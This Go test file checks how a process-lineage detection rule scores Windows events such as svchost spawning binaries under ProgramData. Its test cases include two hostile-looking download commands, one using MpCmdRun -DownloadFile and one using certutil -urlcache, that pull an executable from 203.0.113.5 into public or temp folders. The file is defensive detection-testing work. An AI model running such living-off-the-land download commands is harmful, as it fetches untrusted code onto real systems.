package detect

import (
	"strings"
	"testing"

	"tracefall/internal/model"
)

// Derived from a real case event (identifiers redacted; Security 4688): svchost.exe ->
// a non-Defender binary under ProgramData with empty command line. A ProgramData
// path is the only "corroboration"; that is not enough for a high lead, but the
// event must not disappear either. (Stock Windows Defender Platform MpCmdRun.exe
// scheduled scans are explicitly allowlisted unless suspicious flags appear.)
func TestLineageProgramDataOnlyIsLowNotHigh(t *testing.T) {
	e := caseSemanticsEvent(t, "lineage_programdata_case_redacted.json")
	e.ProcessName = "updater.exe"
	e.ProcessPath = `C:\ProgramData\Contoso\Agent\updater.exe`
	got := (suspiciousParentChildLineage{}).Evaluate([]model.Event{e})
	if len(got) != 1 {
		t.Fatalf("ProgramData-only svchost child must stay visible as one finding, got %+v", got)
	}
	if got[0].Severity != model.SeverityLow || got[0].Confidence != model.ConfidenceLow {
		t.Errorf("ProgramData-only corroboration = %s/%s; want low/low", got[0].Severity, got[0].Confidence)
	}
	if !strings.Contains(strings.ToLower(got[0].Description), "programdata") {
		t.Errorf("description does not say why it is weak: %s", got[0].Description)
	}
}

// The relaxation is about the path marker only, not about Defender: a
// planted ProgramData binary with an empty command line gets the same low
// lead, and real indicators or user-writable paths keep the high lead.
func TestLineageProgramDataDoesNotSuppressRealIndicators(t *testing.T) {
	for _, tc := range []struct {
		name, path, cmd string
		want            string
	}{
		{"spoofed programdata name, empty command", `C:\ProgramData\Updater\MpCmdRun.exe`, "", model.SeverityLow},
		{"programdata with download command", `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
			`MpCmdRun.exe -DownloadFile -url http://203.0.113.5/a.exe -path C:\Users\Public\a.exe`, model.SeverityHigh},
		{"appdata path", `C:\Users\x\AppData\Local\Temp\MpCmdRun.exe`, "", model.SeverityHigh},
		{"certutil from svchost", `C:\Windows\System32\certutil.exe`, `certutil -urlcache -f http://203.0.113.5/x c:\windows\temp\x`, model.SeverityHigh},
	} {
		t.Run(tc.name, func(t *testing.T) {
			e := caseSemanticsEvent(t, "lineage_programdata_case_redacted.json")
			e.ProcessPath, e.CommandLine = tc.path, tc.cmd
			if strings.Contains(strings.ToLower(tc.path), "certutil") {
				e.ProcessName = "certutil.exe"
			}
			got := (suspiciousParentChildLineage{}).Evaluate([]model.Event{e})
			if len(got) != 1 {
				t.Fatalf("want one finding, got %+v", got)
			}
			if got[0].Severity != tc.want {
				t.Errorf("severity = %s; want %s (%s)", got[0].Severity, tc.want, got[0].Description)
			}
		})
	}
}
